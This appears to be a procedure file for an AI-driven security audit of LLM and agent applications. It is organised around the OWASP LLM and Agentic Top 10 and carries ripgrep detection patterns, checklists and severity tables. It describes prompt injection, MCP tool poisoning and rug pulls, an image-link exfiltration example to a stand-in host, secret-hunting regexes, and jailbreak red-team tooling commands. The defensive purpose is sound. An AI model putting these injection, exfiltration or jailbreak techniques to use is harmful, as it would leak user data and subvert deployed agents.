# LLM and Agent Application Security

## Procedure (Phase 6b)

Runs when the app calls a model at all (SDK, gateway or raw HTTP). Work the OWASP LLM Top 10
2025 in this order:

1. [Map the pipeline](#map-the-pipeline-first).
2. For every flow: prompt injection (direct and indirect), tool-call risks, guardrails in and
   out, PII and sensitive information leakage. Then output rendering, caps and client-side exposure.
3. Run every applicable case in `llm-test-cases.md` statically and hand the user the unrun ones.

Two current OWASP lists apply. LLM ids here are the **LLM Top 10 2025**, as in
`compliance-mapping.md`; write the year (`LLM06:2025`), because the **LLM Top 10 2026** (August
2026) renumbers, 2025 to 2026: 03 to 04, 04 to 05, 05 to 10, 06 to 03, 07 to 08 (renamed Hidden
Context Exposure), 08 to 09, 09 to 07, 10 to 06; 01 and 02 stay. The **Top 10 for Agentic Applications 2026** matters once
the model has tools: ASI01 Agent Goal Hijack, ASI02 Tool Misuse and Exploitation, ASI03
Identity and Privilege Abuse, ASI04 Agentic Supply Chain Vulnerabilities, ASI05 Unexpected
Code Execution (RCE), ASI06 Memory & Context Poisoning, ASI07 Insecure Inter-Agent
Communication, ASI08 Cascading Failures, ASI09 Human-Agent Trust Exploitation, ASI10 Rogue
Agents.

## Contents
- [Map the pipeline first](#map-the-pipeline-first)
- [Static detection](#static-detection)
- [LLM01: untrusted input in the system prompt](#llm01-untrusted-input-in-the-system-prompt)
- [LLM01: indirect injection paths](#llm01-indirect-injection-paths)
- [LLM05: unsanitized model output](#llm05-unsanitized-model-output)
- [LLM06: over-permissive tools](#llm06-over-permissive-tools)
- [Tool-call risks](#tool-call-risks)
- [LLM10: no token or cost caps](#llm10-no-token-or-cost-caps)
- [LLM07/LLM02: prompt or key in client code](#llm07llm02-prompt-or-key-in-client-code)
- [Guardrails in and out](#guardrails-in-and-out)
- [PII and sensitive information leakage](#pii-and-sensitive-information-leakage)
- [Agent and tool-calling checklist](#agent-and-tool-calling-checklist)
- [MCP server security](#mcp-server-security)
- [Dynamic red-teaming tools](#dynamic-red-teaming-tools)
- [What needs authorization](#what-needs-authorization)

## Map the pipeline first

Write one line per LLM entry point:

`input source -> prompt assembly (file:line) -> model call -> tools -> output sink -> storage and logs`

Phase 0's few SDK names miss other providers, gateways and raw HTTP:

```bash
# SDKs, gateways, agent frameworks (imports and manifests)
rg -n -i '(\b(openai|anthropic|genai|generativeai|generative-ai|vertexai|mistralai|cohere\b|groq\b|litellm|ollama|huggingface|bedrock|openrouter|langchain|langgraph|llama[-_]?index|crewai|autogen\b|semantic[-_]kernel|pydantic[-_]ai)|@ai-sdk|@mastra)' -g 'package.json' -g 'requirements*.txt' -g 'pyproject.toml' -g '*.{py,js,ts,jsx,tsx,go,java,rb,php,cs}'
# raw calls to provider endpoints (never request them)
rg -n 'api\.(openai|anthropic|mistral|groq|cohere|deepseek|perplexity|together|x)\.(com|ai|xyz)|openai\.azure\.com|generativelanguage\.googleapis|aiplatform\.googleapis|openrouter\.ai/api|/v1/(chat/completions|messages|responses)|:11434'
# vector stores, chat widgets, bot webhooks
rg -n -i 'pinecone|weaviate|qdrant|chroma(db)?\b|pgvector|milvus|faiss|lancedb|redisvl|match_documents|\buseChat\b|st\.chat_input|gr\.ChatInterface|chainlit|@copilotkit|@assistant-ui|slack[-_/]bolt|discord(\.js|\.py)?\b|telegraf|telegram|botbuilder|graph\.facebook\.com'
```

Coverage gets `llm flows: <checked>/<enumerated>`, unchecked ones named; unread code is not
checked. Past about 10 flows, batch them to verifier subagents (`triage.md` → Subagent contract).
Behaviour configured in a vendor dashboard is `needs_validation`.

## Static detection

Start with Semgrep rather than hand-rolling rules. It runs natively on Windows now and
ships relevant packs:

```bash
semgrep --config p/ai-best-practices --config p/shadow-ai-pro --metrics=off .
```

`p/ai-best-practices` covers prompt injection, unrestricted tool use and unsafe
integrations. `p/shadow-ai-pro` covers hardcoded keys, missing guardrails and insecure
agent configuration across the OpenAI, Anthropic, Gemini and Cohere SDKs.

The patterns below are the offline triage path and the basis for manual verification.

## LLM01: untrusted input in the system prompt

```bash
rg -n --pcre2 '"role"\s*:\s*"system".{0,200}(f["'\'']|\+\s*\w|\.format\(|%\s)' -g '*.py'
rg -n --pcre2 'system\s*=\s*(f["'\'']|["'\''][^"'\'']*["'\'']\s*\+|\w+\s*\+)' -g '*.py'
rg -n -U --pcre2 'role:\s*["'\'']system["'\''][\s\S]{0,200}\$\{' -g '*.{js,ts,jsx,tsx}'
rg -n --pcre2 'system:\s*`[^`]*\$\{' -g '*.{js,ts,jsx,tsx}'
```

The triage rule: a variable in the *system* slot that a lower-trust party can influence
is a finding (a server-set date or a fixed enum is not). The slot is also spelled
`instructions`, `system_instruction`, `SystemMessage` or role `developer`. Retrieved documents, tool results, web pages and file contents all count
as untrusted, because indirect injection is the same vulnerability with a longer path.

Fix: keep untrusted content in a clearly delimited user turn, never the system role.
Length-cap and strip control characters. Treat the model's output as untrusted too.

## LLM01: indirect injection paths

Someone plants text that a later run reads; writer and victim differ.

```bash
# source text spliced into the system slot
rg -n -i '((system(_?prompt|_?instructions?|_?message)?|instructions)["\x27]?\s*(\+=|=|:)|SystemMessage\(\s*(content\s*=)?)\s*(f["\x27].*\{|`.*\$\{|["\x27].*["\x27]\s*\+).*(doc|chunk|context|retriev|result|page|email|ticket|profile|\bbio|memor|upload|ocr)' -g '*.{py,js,ts,jsx,tsx}'
rg -n 'role["\x27]?\s*:\s*["\x27](system|developer)["\x27]\s*,\s*["\x27]?content["\x27]?\s*:\s*[a-z_]' -g '*.{py,js,ts}'
# where outside text enters
rg -n 'similarity_?[Ss]earch|[Rr]etriever\(|PdfReader|PyPDFLoader|pdfplumber|pdf-parse|mammoth|docx2txt|WebBaseLoader|BeautifulSoup|cheerio|Readability|trafilatura'
rg -n 'imaplib|imapflow|mailparser|simpleParser|(issue|comment)\.body|ticket\.(body|description)|[Mm]emory\.(add|save|put)\(|pytesseract|tesseract\.js|detect_document_text|image_url|input_image'
```

A source counts when:

- **RAG documents** (read the ingestion job): an outsider or user adds text another user retrieves.
- **Uploads, image, audio, OCR text:** the run has tools or data beyond the uploader's own.
- **Web pages:** the author is untrusted and the run has tools or private data.
- **Email, tickets, issues:** an outside sender reaches a run with tools or internal data.
- **Tool and MCP results:** a result lands in the system slot or triggers an ungated side effect.
- **Profile fields, memory:** one party's text is re-read as instructions, or enters another's prompt.

Evidence, each with `file:line`: who can write the source, and what the run reading it can do.
**Not a finding:** a user's own upload answered only to them, no tools or other data. Severity:
Critical for an unauthenticated writer with data loss or exfiltration; High for an authenticated one
reaching tools or others' data; Medium if only the answer is misled. Fix: keep it out of the system
slot, gate side effects once untrusted text is in context, restrict who writes. Delimiters help but
are not a control.

## LLM05: unsanitized model output

The finding is a renderer present with no sanitizer in the same module.

```bash
rg -n 'dangerouslySetInnerHTML' -g '*.{jsx,tsx,js,ts}'
rg -n 'v-html|\[innerHTML\]|@html' -g '*.{vue,html,svelte,ts}'
rg -n 'marked\(|markdown-it|react-markdown|showdown' -g '*.{js,ts,jsx,tsx}'
rg -n 'DOMPurify|sanitize-html|rehype-sanitize|bleach|nh3'   # absence is the finding
```

Also check for model output reaching an interpreter, which is the escalation from XSS
to code execution:

```bash
rg -n --pcre2 '\b(eval|exec|Function|child_process|execSync)\s*\(' -g '*.{js,ts}'
rg -n 'os\.system|subprocess\.(run|call|Popen).*shell\s*=\s*True' -g '*.py'
rg -n 'render_template_string|Markup\(|\|\s*safe' -g '*.{py,html}'
```

## LLM06: over-permissive tools

LangChain flags the dangerous options in the keyword name itself, which makes them easy
to find:

```bash
rg -n 'allow_dangerous_(requests|tools|deserialization)\s*=\s*True' -g '*.py'
rg -n 'PythonREPLTool|PythonAstREPLTool|ShellTool|BashProcess' -g '*.py'
rg -n 'create_sql_agent|SQLDatabaseChain|SQLDatabase\.from_uri' -g '*.py'
```

Then inspect the tool schemas. A free-text parameter is the antipattern:

```bash
rg -n --pcre2 '"(query|sql|command|cmd|code|path|url|script)"\s*:\s*\{\s*"type"\s*:\s*"string"' -g '*.{py,js,ts,json}'
rg -n 'additionalProperties'            # absence in a tool schema is the finding
rg -n 'autoApprove|auto_approve|tool_choice.*required'
```

Also flag any tool implementation that fetches a model-supplied URL, which is both an
SSRF primitive and an exfiltration channel, or writes to a model-supplied path.

## Tool-call risks

Injected text steers calls and arguments, so authorization lives in the tool implementation.
The first command lists tool files; run the rest on those.

```bash
rg -l '@tool\b|@function_tool|\btool\(\s*\{|\btools\s*[:=]|input_schema|inputSchema|function_declarations|registerTool'
# identity the model gets to choose
rg -n '\b(user|tenant|account|org|organization|customer|owner)(_id|Id)["\x27]?\s*:\s*(z\.|\{\s*["\x27]?type|str\b|int\b|string\b)'
# privileged client (confused deputy; -o: the rest of the line can hold the key) and raw arguments
rg -no 'service_?[Rr]ole|SERVICE_ROLE|serviceAccount|supabaseAdmin|admin_?[Cc]lient|db_admin'
rg -n 'JSON\.parse\([^)]*arguments|json\.loads\([^)]*arguments|\*\*\s*(json\.loads|(tool_)?(args|arguments)\b|\w+\.input\b)'
# tools that send (-o: a webhook URL is a secret), tools that destroy, the approval gate
rg -no -i 'send_?(e?mail|message|sms)|smtplib|postMessage|webhook_?url'
rg -n -i '\b(def|function|const)\s+(delete|drop|remove|destroy|refund|transfer|pay|charge|cancel|revoke|purge)|\b(delete|remove|destroy|refund|transfer|pay|charge|cancel|revoke|purge)\w*\s*:\s*tool\('
rg -n 'needsApproval|toolApproval|needs_approval|HumanInTheLoopMiddleware|interrupt\(|canUseTool|bypassPermissions|[Dd]angerously_?[Ss]kip'
```

| Check | Evidence | Not a finding | Severity, fix |
|---|---|---|---|
| Model-chosen identity (ASI03) | user or tenant id is a tool argument that scopes data or action | object id also filtered by session user; role-checked admin tool | High, Critical if unauthenticated. Take it from the session |
| Confused deputy (ASI03) | service credential, no end-user check in the body | owner filter from the session | High. Check ownership |
| Argument validation (ASI02) | unbounded arguments reach a query, path, URL or amount | schema plus range or allowlist | High for write, spend, fetch; Medium read. Validate server side |
| Read-to-send chain (ASI01, ASI02) | one run holds untrusted text, private data and a send to a model-picked destination | recipient fixed server side | High, Critical if the text is unauthenticated. Allowlist or split |
| Destructive action (ASI09) | delete, pay or send with no approval, or gate bypassed | reversible and owner-scoped; approval in UI or API (read it) | By harm. Approve resolved parameters |

See also the [Agent and tool-calling checklist](#agent-and-tool-calling-checklist).

## LLM10: no token or cost caps

```bash
rg -n 'messages\.create\(|chat\.completions\.create\(|generate_content\(' -g '*.{py,js,ts}'
rg -n 'max_tokens|max_output_tokens|maxTokens'      # absence at a call site is the finding
rg -n 'max_iterations|max_execution_time|maxSteps|recursion_limit'
rg -n 'rate.?limit|slowapi|express-rate-limit|Upstash'
```

Three distinct findings live here: a call site with no output cap, an agent executor
with no iteration bound, and an unauthenticated API route that calls a paid model with
no rate limit. The last one is someone else's bill.

## LLM07/LLM02: prompt or key in client code

```bash
rg -n 'dangerouslyAllowBrowser\s*:\s*true' -g '*.{js,ts,jsx,tsx}'
rg -no --pcre2 '(NEXT_PUBLIC_|VITE_|REACT_APP_|EXPO_PUBLIC_)\w*(API_KEY|SECRET|ANTHROPIC|OPENAI)'
rg -l --pcre2 '\b(sk-ant-[A-Za-z0-9_-]{20,}|sk-[A-Za-z0-9]{20,}|AIza[0-9A-Za-z_-]{35})'
rg -n --pcre2 '(SYSTEM_PROMPT|systemPrompt|system\s*:\s*`)' -g 'src/**' -g 'app/**' -g '*.{jsx,tsx,vue,svelte}'
```

`dangerouslyAllowBrowser: true` is unambiguous: the SDK has been explicitly told to run
in a browser, which ships the API key to every visitor.

A system prompt in any file that reaches the bundle is LLM07 by construction. It is not
a leak risk, it is already leaked. Report it as disclosed, not as at-risk.

## Guardrails in and out

A prompt sentence ("never reveal X") is not a control. A classifier or moderation call is defence
in depth, not a boundary (and harm moderation is not injection or PII detection). A missing
guardrail is a finding only when a boundary is crossed (`triage.md`), else a hardening note.

```bash
# what exists, and whether it is switched off
rg -n 'moderations\.create|guardrailConfig|apply_guardrail|ApplyGuardrail|llm[-_]guard|nemoguardrails|from guardrails|presidio|[Pp]rompt[Ss]hield|shieldPrompt|(input|output)_guardrail|safety_?[Ss]ettings'
rg -n 'BLOCK_NONE|HarmBlockThreshold\.OFF|threshold["\x27]?\s*[:=]\s*["\x27](OFF|off)\b'
# input: client-built message array (forged system, assistant or tool turns)
rg -n '(req|request)\.(body|json)(\.messages\b|\[["\x27]messages)|\{[^}]*\bmessages\b[^}]*\}\s*=\s*(await\s+)?(req|request)\.(json\(\)|body)' -g '*.{py,js,ts}'
# output: parsed, rendered, or streamed
rg -n '(JSON\.parse|json\.loads)\([^)]*(content|completion|output_text|response|\.text\b)'
rg -n '<(ReactMarkdown|Markdown|Streamdown)\b|marked(\.parse)?\(|st\.markdown\(|v-html'
rg -n 'stream["\x27]?\s*[:=]\s*(true|True)|streamText|\.stream\(|StreamingResponse|streamProcessingMode'
# absence is the evidence: image and link limits, stop reason
rg -n 'img-src|allowedElements|disallowedElements|urlTransform|FORBID_TAGS'
rg -n 'finish_?[Rr]eason|stop_?[Rr]eason|\.refusal\b'
# fail-open: run on the files that call a guardrail
rg -n -U 'except[^\n]*:\s*\n\s*(pass\b|return\b|continue\b)|catch\s*(\([^)]*\))?\s*\{\s*(\}|return\b)'
```

| Check | Evidence | Not a finding | Severity, fix |
|---|---|---|---|
| Role separation | client message array passes unfiltered and a forged turn satisfies an approval or drives a tool | no tools or private data (note) | High. Accept only new user text |
| Input length, type | unbounded input to a paid call | capped at framework or proxy | As LLM10. Schema, per-user limits |
| Output schema | parsed output drives a decision or write unvalidated | validated before use | By sink. Validate, default deny |
| HTML, markdown, links | untrusted text plus private data, remote images rendered (`![x](https://example.invalid/?d=...)`; HTML sanitisers keep them) | plain text; image hosts limited or CSP served | High. Allowlist hosts, CSP `img-src` |
| Secrets, PII | context holds what this requester must not see | nothing sensitive in context (note) | As PII below. Keep it out of context |
| Refusal, grounding | truncated, refused or ungrounded answer gates an action | display only | Medium, High for access or money. Check stop reason, sources |
| Streaming | chunks leave before the filter runs; Bedrock asynchronous guardrail mode (cannot mask) | checked before flush | As the filter's purpose. Buffer |
| Fail-open | guardrail error or timeout lets the request through | handler blocks (read its return) | As its purpose. Fail closed, alert |
| Parallel guardrail | OpenAI Agents SDK input guardrails run alongside the agent by default, tools can fire first | no side-effect tools, or `run_in_parallel=False` | By tool. Make it blocking |

## PII and sensitive information leakage

Cite field names and `file:line`, never a value.

```bash
# whole records sent to the provider
rg -n '(JSON\.stringify|json\.dumps)\(\s*\w*(user|customer|patient|employee|member|account|profile|record)|\b(user|customer|patient|employee|member|profile)\w*\.(model_dump|to_dict|toJSON)\('
# retrieval: each hit needs a tenant or ACL filter from the session, or RLS as the user
rg -n -A4 'similarity_?[Ss]earch\w*\(|as_?[Rr]etriever\(|\.query\(\s*(\{|query_texts|query_embeddings|vector)|query_points\(|rpc\(["\x27]match_|<=>|<->'
# history, memory, cache: shared, or keyed by a client-supplied id
rg -n '^(export\s+)?(const|let|var)\s+(messages|history|chat_?[Hh]istory|conversations?|memory)\b[^=]*=\s*(\[|\{|new Map)|^(messages|history|chat_history|conversations?|memory)\s*(:[^=]+)?=\s*(\[|\{|deque)'
rg -n '(conversation|session|thread|chat)_?[Ii]d\b.*\b(req|request)\.(body|json|query|args|params)|\b(req|request)\.(body|json|query|args|params)\W.{0,20}(conversation|session|thread|chat)_?[Ii]d|SemanticCache|GPTCache|set_llm_cache|semantic_?[Cc]ache'
# logs, traces, analytics, then the redaction switches
rg -n -i '(console\.\w+|log(ger|ging)?\.\w+|print|posthog\.capture|analytics\.track)\(.*\b(prompt|messages|completion|response|user_?input|user_?message)\b'
rg -n 'langfuse|LANGSMITH_TRACING|LANGCHAIN_TRACING|langsmith|helicone|traceloop|openinference|braintrust|agentops|experimental_telemetry|registerTelemetry|(openAI|anthropicAI|vercelAI)Integration|sendDefaultPii|send_default_pii'
rg -n 'LANGSMITH_HIDE_|anonymizer|hide_?[Ii]nputs|mask_otel_spans|\bmask\s*[:=]|recordInputs\s*:\s*false'
# secrets or internal rules in the system prompt: file names only, never print the match
rg -l -i -U '(system_?prompt\w*|instructions)\s*[:=]\s*(f?"""|`|f?["\x27])[\s\S]{0,800}?(password|api[_ -]?key|secret|bearer |://\w+:|internal (only|notes)|confidential|do not (reveal|share|disclose))'
# training data and provider-side storage
rg -n 'fine_?[Tt]uning\.jobs\.create|purpose["\x27]?\s*[:=]\s*["\x27]fine-tune|SFTTrainer|\bstore["\x27]?\s*[:=]\s*(true|True)'
```

| Check | Evidence | Not a finding | Severity, fix |
|---|---|---|---|
| Sent without need | unneeded fields reach the prompt | only needed fields | High for credentials, government, health, payment; else Medium. Pick or redact |
| Unfiltered retrieval (LLM08) | mixed users' or tenants' content, no filter from the session (from request or model does not count) | public corpus; RLS verified under the user's token | High, Critical if unauthenticated. Filter at query |
| Shared history, cache (ASI06) | one list for all requests; client id with no owner check; cache matched on similarity alone | keyed by authenticated user; single-user CLI | High. Key and check by user |
| Logs, traces | content recorded; AI SDK telemetry and Sentry AI integrations record inputs and outputs unless off | redacted before export; metadata only | Medium, High if credentials or widely readable. Mask |
| System prompt | secret, internal data, or a prompt rule as only authorization; assume users can extract it | persona, tone, format | Credential Critical or High, rotate; data Medium. Move out |
| Training data | real users' records or chats exported unfiltered | synthetic or public | Medium, High if the model serves others. Minimise |

Retention, training use, region, processing terms and consent are account or contract settings:
`needs_validation`, naming who can check. For GDPR and DPDPA see `compliance-mapping.md`: report
what data goes where, draw no legal conclusion.

## Agent and tool-calling checklist

Work this when the app gives a model database, shell, HTTP or filesystem access.

**Identity and credentials (ASI03).** The agent should hold its own identity, not the
app's service account or the user's session token, so it is independently auditable and
revocable. Database access should be a read-only role constrained by row-level security
or an explicit view, not the migration user. Prefer short-lived tokens over long-lived
tokens in `.env`. Scope credentials per tool so one leak does not grant the rest.

**Blast radius (ASI02, ASI05).** Tools should be an explicit allowlist, not every method
on a class. Reject generic escape hatches: `run_sql`, `execute`, `shell`,
`http_request(url)` and `read_file(path)` with free-text parameters. Replace them with
narrow typed verbs such as `get_order(order_id)`, with `additionalProperties: false`.
Separate write, delete, spend and send operations from reads and gate them individually.

**Human in the loop (ASI09).** Destructive, financial and outbound-communication
operations need confirmation showing the **fully resolved parameters**, not the model's
summary of them. The confirmation surface must not be renderable by model output, and
approval should be per call rather than a session-wide "always allow".

**Sandboxing (ASI05).** Code execution belongs in a container or microVM with no host
filesystem, egress denied by default, CPU, memory and wall-clock caps, non-root, and
ephemeral. Never `shell=True` with a model-derived string; pass an argv array.

**Bounds and observability (LLM10, ASI08).** Cap iterations, tool calls, wall-clock and
spend per session and per user. Add a circuit breaker on repeated failures. Log every
tool call with inputs, outputs, principal and triggering message, because that log is
the only way to reconstruct a goal hijack afterwards. Use idempotency keys on mutating
tools so a retry loop cannot double-charge.

**Injection surface (ASI01, ASI06).** Tool results, retrieved chunks, web pages and file
contents are untrusted and must never reach the system role or alter tool permissions.
If the agent has persistent memory, check what can write to it and whether memory is
re-read as instructions — that is the poisoning path.

## MCP server security

Risks: tool poisoning, where malicious instructions hide in a tool *description* that
the model reads as context; rug pulls, where a server changes its tool definitions after
approval; tool shadowing, where one server's description overrides a trusted tool's
behaviour; credential theft from environment variables; and typosquatting. The first
malicious MCP package was observed in September 2025.

The scanner was renamed after Snyk acquired Invariant Labs:

```bash
uvx snyk-agent-scan==0.7.2
uvx snyk-agent-scan==0.7.2 inspect     # print tool descriptions without verification
```

Two caveats that matter: **scanning MCP configs executes the commands defined in them**,
so it requires consent and is itself code execution, and tool names and descriptions are
sent to Snyk's API with no documented offline mode. Never pass
`--dangerously-run-mcp-servers`.

Before connecting any MCP server: read the source and full tool schemas, treating
description, parameter names and return schema as injection surface; pin the version and
verify the checksum; hash the tool definitions and re-verify before execution to catch
rug pulls; enforce strict schemas with `additionalProperties: false`; use scoped
per-server credentials; bind local HTTP servers to `127.0.0.1`, never `0.0.0.0`; and
never auto-approve tool calls, which is where shadowing lands.

## Dynamic red-teaming tools

**garak** is the best default for pointing at an endpoint. Detector-based judging means
no second API key:

```bash
py -m pip install garak==0.18.0
python -m garak --target_type rest -G rest.json --probes promptinject,xss,leakreplay
```

The `rest.json` generator config maps `$INPUT` into your request body and names the
response field to read. Flag names differ across releases (`--target_type` on current
main, `--model_type` on older ones), so check `garak --help` before scripting.

**promptfoo** has the best OWASP preset coverage and JUnit output for CI:

```bash
npx --yes promptfoo@0.127.0 redteam init --no-gui
npx --yes promptfoo@0.127.0 redteam run
```

Plugins include `owasp:llm`, `owasp:agentic`, `excessive-agency`, `prompt-extraction`,
`indirect-prompt-injection` and `bola`; strategies include `jailbreak`, `crescendo`
(multi-turn) and encoding variants. Note that attack generation defaults to promptfoo's
hosted service, so your `purpose` string and prompts leave the machine unless you set
`PROMPTFOO_DISABLE_REDTEAM_REMOTE_GENERATION=true`, which the docs admit produces
noticeably weaker attacks.

PyRIT is a framework rather than a scanner, worth reaching for only when the two above
find nothing and you need bespoke multi-turn campaigns. Skip Giskard; its scan docs have
moved to a legacy domain.

For targeted pass/fail cases use `llm-test-cases.md`; live runs need the authorization below.

## What needs authorization

Safe to run automatically: every ripgrep pattern above, Semgrep against a local rule
file, and reading MCP configs to hash tool descriptions yourself.

Announce before running, because data leaves the machine: Semgrep with a registry
config, promptfoo generation with the default remote service, and `snyk-agent-scan`.

**Requires explicit user authorization**: any garak, promptfoo `redteam run`, PyRIT or live
test-case execution. These spend real tokens on the user's key, send hundreds to thousands of
requests, and log deliberately harmful jailbreak content against the user's provider
account, which carries terms-of-service exposure. Most importantly, **if the target is
an agent with tools, the attacks will execute those tools** against whatever database,
mailbox or API they are wired to.

Before running, confirm four things: the target is non-production with non-production
credentials, there is a spend ceiling, which provider key is being charged, and that
tools point at a scratch dataset.
